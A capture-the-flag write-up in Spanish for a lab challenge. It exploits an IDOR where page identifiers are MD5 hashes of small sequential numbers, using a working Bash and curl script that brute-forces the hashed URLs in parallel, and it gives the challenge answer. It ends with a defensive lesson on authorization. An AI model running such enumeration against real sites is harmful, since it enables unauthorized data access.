# Challenge — Apagar la IA (IDOR sobre identificadores hasheados en MD5)

## Consigna

Una Inteligencia Artificial se descontroló y hay que apagarla. Existe un código que lo permite.

Se sabe que ese código es de **16 dígitos** y que está en un archivo HTML del sitio de BlackHackers. Me consiguieron acceso a **2 archivos**, pero el código no está en ninguno de ellos. La tarea es ayudar a encontrarlo.

Una vez que tenga el código, hay que generar su **hash MD5** y enviar ese hash al juez.

---

## Lo que me dieron

- Sitio: `https://chl-7bf6ee1b-c1d8-4c1a-9326-64e0b5e406cd-apagar-ia.softwareseguro.com.ar/`
- La raíz lista dos enlaces, que son las dos páginas a las que tengo acceso:
  - `/codes/0e1422ea79781ee046484893ce0010c4/`
  - `/codes/0602940f23884f782058efac46f64b0f/`
- Cada una de esas páginas devuelve una lista (`<ul>` de `<li>`) con números de unos 9 dígitos. En ninguna aparece el código de 16 dígitos.

---

## Resolución

### ¿Por qué hago esto?

Lo primero que me llamó la atención es que lo que va después de `/codes/` parece un identificador, pero disfrazado: son 32 caracteres hexadecimales, la pinta clásica de un **MD5**. Si eso es el hash de un ID "lindo" (un número chico), entonces el sitio está usando el hash como si fuera un secreto, cuando en realidad es perfectamente **adivinable**.

Esa es la esencia de un **IDOR**: la aplicación me deja pedir un recurso a partir de un identificador que yo controlo, sin validar si tengo permiso para verlo. Que el identificador venga "hasheado" no cambia nada: si el valor original es enumerable, el hash también lo es. Hashear un ID no es autorizar.

### 1. Confirmar la hipótesis: revertir los dos hashes conocidos

Si mi teoría es correcta, los dos hashes que me dieron tienen que ser el MD5 de algún número. Probé a mano con números de 4 dígitos y enseguida cayeron los dos:

| ID (número) | MD5                                | Página |
|-------------|------------------------------------|--------|
| `9912`      | `0e1422ea79781ee046484893ce0010c4` | archivo 1 |
| `9995`      | `0602940f23884f782058efac46f64b0f` | archivo 2 |

```bash
printf '%s' "9912" | md5sum   # -> 0e1422ea79781ee046484893ce0010c4
printf '%s' "9995" | md5sum   # -> 0602940f23884f782058efac46f64b0f
```

Coincidencia exacta. Confirmado: el "identificador secreto" de cada archivo es simplemente `md5(numero)`, y los dos números válidos están en el entorno de 9900/9999. Así que no necesito adivinar nada raro: me alcanza con recorrer un rango de números, hashear cada uno y pedir la página.

### 2. Entender cómo responde el servidor

Antes de automatizar, miré la diferencia entre una página que existe y una que no:

- `md5(9912)` → **HTTP 200**, con el `<ul>` de `<li>` numéricos.
- `md5(123456)` (un número cualquiera) → **HTTP 404**.

Entonces el plan es claro: recorrer un rango de IDs, quedarme con los que devuelven **200** y, dentro de esos, buscar la página cuyo `<li>` contenga un número de **exactamente 16 dígitos**. Esos 16 dígitos son el código que busco. No me hace falta leer todo el HTML: me alcanza con el status 200 y con que aparezca un `<li>` de 16 dígitos.

### 3. El script

Lo armé en Bash con `md5sum` y `curl`, lanzando muchas peticiones en paralelo para no depender del límite de peticiones del Intruder de Burp Community. Para cada número: calcula su MD5, pide `/codes/<md5>/` y, si responde 200, busca un `<li>` con 16 dígitos.

```bash
#!/bin/sh
# Brute-force IDOR: md5(n) -> /codes/<md5>/, detectar pagina 200 con un <li> de 16 digitos.
BASE="https://chl-7bf6ee1b-c1d8-4c1a-9326-64e0b5e406cd-apagar-ia.softwareseguro.com.ar/codes/"
n="$1"
h=$(printf '%s' "$n" | md5sum | awk '{print $1}')
body=$(curl -s -w '\nHTTPCODE:%{http_code}' --max-time 25 "$BASE$h/")
code=$(printf '%s' "$body" | sed -n 's/.*HTTPCODE:\([0-9]*\)$/\1/p' | tail -1)
# Buscar un numero de 16 digitos dentro de un <li>
hit=$(printf '%s' "$body" | grep -oE '<li>[0-9]{16}</li>' | head -1 | grep -oE '[0-9]{16}')
if [ -n "$hit" ]; then
  echo "FOUND n=$n md5=$h code16=$hit http=$code"
fi
```

### 4. Cómo ejecutarlo

Guardo el script como `brute.sh` y recorro el rango con 40 peticiones en paralelo. Como los dos IDs válidos conocidos estaban cerca de 9900/9999, arranqué el barrido ahí y lo extendí un poco hacia arriba:

```bash
seq 9912 13000 | xargs -P 40 -I{} sh brute.sh {}
```

### Resultado

A los pocos segundos saltó el hit:

```
FOUND n=11520 md5=cdf49f5251e7b3eb4f009483121e9b64 code16=5524663362514956 http=200
```

Es decir, la página escondida estaba en:

```
/codes/cdf49f5251e7b3eb4f009483121e9b64/   (= md5("11520"))   -> HTTP 200
    ...
    <li>5524663362514956</li>
    ...
```

Entrando a esa página en el navegador se ve el código de 16 dígitos entre el resto de los números de 9 dígitos:

![Página oculta con el código de 16 dígitos](Apagar%20la%20IA%20-%20pagina%20con%20el%20codigo.png)

- **ID vulnerable:** `11520`
- **Código de 16 dígitos:** `5524663362514956`

Como el juez pide el **MD5 del código**, lo calculo:

```bash
printf '%s' "5524663362514956" | md5sum
# -> a8e0e8ff02dde0f62fdf4de5142d7de0
```

- **Código para el juez (MD5 del código):** `a8e0e8ff02dde0f62fdf4de5142d7de0`
- Desafío superado ✅

El juez aceptó el hash y marcó el laboratorio como resuelto:

![Flag correcta — Apagar la IA resuelto](Apagar%20la%20IA%20-%20flag%20correcta.png)

---

## Lo que deja el ejercicio

El sitio apoyaba toda su "seguridad" en que el identificador de cada archivo fuera un MD5, como si ese hash fuera imposible de adivinar. Pero el hash se calculaba sobre un **número chico y secuencial**, así que enumerarlo fue trivial: hashear es una función pública, no un control de acceso.

Es el mismo patrón que un IDOR con IDs numéricos, solo que con una capa cosmética encima. La defensa real no pasa por **ofuscar** el identificador, sino por **autorizar**: el servidor tendría que comprobar que el usuario tiene permiso para ver *ese* archivo, y devolver `404`/`403` de forma indistinguible para los recursos a los que no debería llegar, en lugar de confiar en que nadie va a adivinar el hash.
